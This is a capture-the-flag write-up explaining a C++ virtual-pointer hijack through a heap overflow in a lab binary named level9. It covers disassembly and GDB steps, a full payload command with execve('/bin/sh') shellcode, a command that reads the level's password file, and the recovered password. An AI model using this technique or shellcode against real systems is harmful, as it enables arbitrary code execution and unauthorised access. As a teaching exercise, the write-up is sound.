# Intro

This guide describes the process used to exploit a C++ virtual pointer (vptr) overwrite vulnerability in the level9 executable. The vulnerability is caused by an unbounded memory copy into a heap-allocated C++ object, allowing an attacker to overflow into adjacent heap chunks.

The objective is to overflow the first object, overwrite the vptr of an adjacent second object, and redirect execution to a shellcode payload when the program attempts to call a virtual method.

# Exploit

The level9 binary contains a heap-based buffer overflow flaw involving C++ objects. When C++ objects with virtual methods are allocated on the heap, the compiler automatically inserts a hidden Virtual Table Pointer (vptr) at the very beginning of the object in memory.

The exploit abuses a buffer overflow to:

* Fill the first object's buffer.
* Overflow into the adjacent second object.
* Overwrite the second object's vptr with an attacker-controlled heap address.
* Forge a fake Virtual Table (vtable) inside the first object.
* Redirect execution flow to shellcode when the virtual method is called.

---

## Type of Exploit

C++ Virtual Table (vptr) Hijacking via Heap Overflow

In C++, virtual functions are resolved dynamically at runtime using a vtable.

Every object of a polymorphic class contains a vptr (usually located in the first 4 bytes of the object) that points to an array of function pointers (the vtable). When a virtual function is called, the program reads the vptr, looks up the correct function pointer in the vtable, and jumps to it.

By overwriting the vptr of an object, an attacker can trick the program into using a fake vtable. When the program attempts to call a legitimate virtual function, it instead dereferences the fake vtable and executes the attacker's payload.

---

# Step by step

Step 0 – Execute the Binary

Start the binary normally to understand its expected input:

```bash
./level9 AAAA
```

---

## Step 1 – Finding Allocation size in disassembly

Before exploiting, we need to determine how large the vulnerable heap objects are. We can do this by examining the disassembly:

```bash
objdump -d level9
```

Look at the main function for calls to the C++ memory allocator, operator new. In disassembly, this appears as a call to _Znwj.

```bash
 8048610:	movl   $0x6c,(%esp)
 8048617:	call   8048530 <_Znwj@plt>
```

### Result
The instruction `movl $0x6c, (%esp)` pushes the allocation size onto the stack before calling new.
The object size is: `0x6c = 108 bytes`.

---

## Step 2 – Calculating Padding Size

C++ objects on 32-bit systems begin with the hidden virtual pointer:

```text
[ vptr (4 bytes) ][ object fields / data buffer ]
```

Because the total object size is 108 bytes, the space available for data after the vptr is:
```text
108 - 4 = 104 bytes.
```

### Result
To cleanly overflow Object A and reach the exact start of Object B (where Object B's vptr lives), we need exactly 104 bytes of padding.
Padding payload: `"A" * 104`

---

## Step 3 – Locating Virtual Call via Disassembly

We need to confirm exactly how the program dispatches the virtual function, so we know how it will use our overwritten pointer.

```bash
objdump -d level9
```

Look for the standard indirect call sequence used for C++ virtual dispatch:

```bash
 804867c:    mov    0x10(%esp),%eax
 8048680:    mov    (%eax),%eax
 8048682:    mov    (%eax),%edx
 8048684:    mov    0x14(%esp),%eax
 8048688:    mov    %eax,0x4(%esp)
 804868c:    mov    0x10(%esp),%eax
 8048690:    mov    %eax,(%esp)
 8048693:    call   *%edx 
```

### Result
This sequence confirms the exploit path. If we overwrite Object B's vptr with a heap address we control, `%edx` will load our fake function pointer, and `call *%edx`¸ will execute our payload.

---

## Step 4 – Locate the Heap Address (Dynamic Analysis)

While objdump shows us the logic, we must use GDB to find the exact memory address where our payload lands on the heap.

```bash
gdb ./level9 
(gdb)break *0x804861c //Right after call of new
(gdb)run AAAA
(gdb)info registers eax
(gdb)eax 0x804a008
```

Result (The Offset Calculation)
The address returned by the allocator (0x804a008) points to the very beginning of the C++ object. However, the first 4 bytes of this object are reserved for the virtual table pointer (vptr). 

Our user-controlled input (the `annotation` buffer) begins immediately AFTER the vptr. Therefore, we must add 4 bytes to the base address to find where our payload actually starts in memory:
0x804a008 + 4 = 0x0804a00c

This calculated address (0x0804a00c) is where our fake vtable and shellcode will reside, making it our target execution address.

---

## Step 5 – Understand the Payload Construction

The exploit payload is constructed as follows:

```text
[ Fake Function Pointer ] + [ 104 bytes Padding ] + [ Overwritten vptr ] + [ Shellcode ]
```

*Little-Endian Formatting Note*
Because x86 architecture is Little-Endian, memory addresses must be written into the payload in reverse byte order (Least Significant Byte first). 
The target address `0x0804a00c` is split into bytes: 08, 04, a0, 0c.
Reversed for the payload, it becomes: `\x0c\xa0\x04\x08`.

1. Fake Function Pointer (\x0c\xa0\x04\x08)
Placed at the very beginning of the buffer. This acts as our fake vtable, pointing back to the start of our user-controlled data.

2. Padding ("A" * 104)
Fills the remainder of Object A so we perfectly align with Object B.

3. Overwritten vptr (\x0c\xa0\x04\x08)
This overwrites Object B's vptr. When the program tries to resolve the virtual function, it reads this address, tricking the program into believing the vtable is located at `0x0804a00c` (the start of our payload).

4. Shellcode (\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80)
Standard x86 Linux `execve("/bin/sh")` shellcode.

Assambled payload is:

```bash
./level9 $(python -c 'print("\x0c\xa0\x04\x08" + "A"*104 + "\x0c\xa0\x04\x08" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80")')
```

---

## Step 6 - Run the Payload

```bash
./level9 $(python -c 'print("\x0c\xa0\x04\x08" + "A"*104 + "\x0c\xa0\x04\x08" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80")')
```

---

## Step 7 – Retrieve the Password

After successful execution, the password may be retrieved as instructed in the subject.

Example:

```bash
cat /home/user/level9/.pass
```

The password should then be recorded for use in the next level.

---

# Final Exploit Walkthrough

```bash

./level9 $(python -c 'print("\x0c\xa0\x04\x08" + "A"*104 + "\x0c\xa0\x04\x08" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80")')
```
---

Summary Cheat Sheet

Payload Field   | Value                   | Source / Discovery Method
----------------|-------------------------|-----------------------------------------
Object Size     | 108 bytes               | Found via objdump -d
Padding         | 104 bytes               | Object Size (108) minus vptr size (4)
Heap Address    | 0x0804a00c              | Found dynamically via GDB heap inspection
Target Overwrite| Object B's vptr         | Offset 108 bytes from start
Shellcode       | \x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80             | Standard x86 execve shellcode

---

# Why This Works

The hijack: The program calls the virtual function on Object B. It looks at Object B's overwritten vptr and goes to [TARGET_HEAP_ADDRESS].

The fake vtable: At `0x0804a00c`, the program expects to find a function pointer. It reads the first 4 bytes and treats that as the address to jump to.

The jump: The program jumps to `0x0804a00c` and begins executing instructions, eventually sliding into the shellcode.
---

# Pass

```text
f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728
```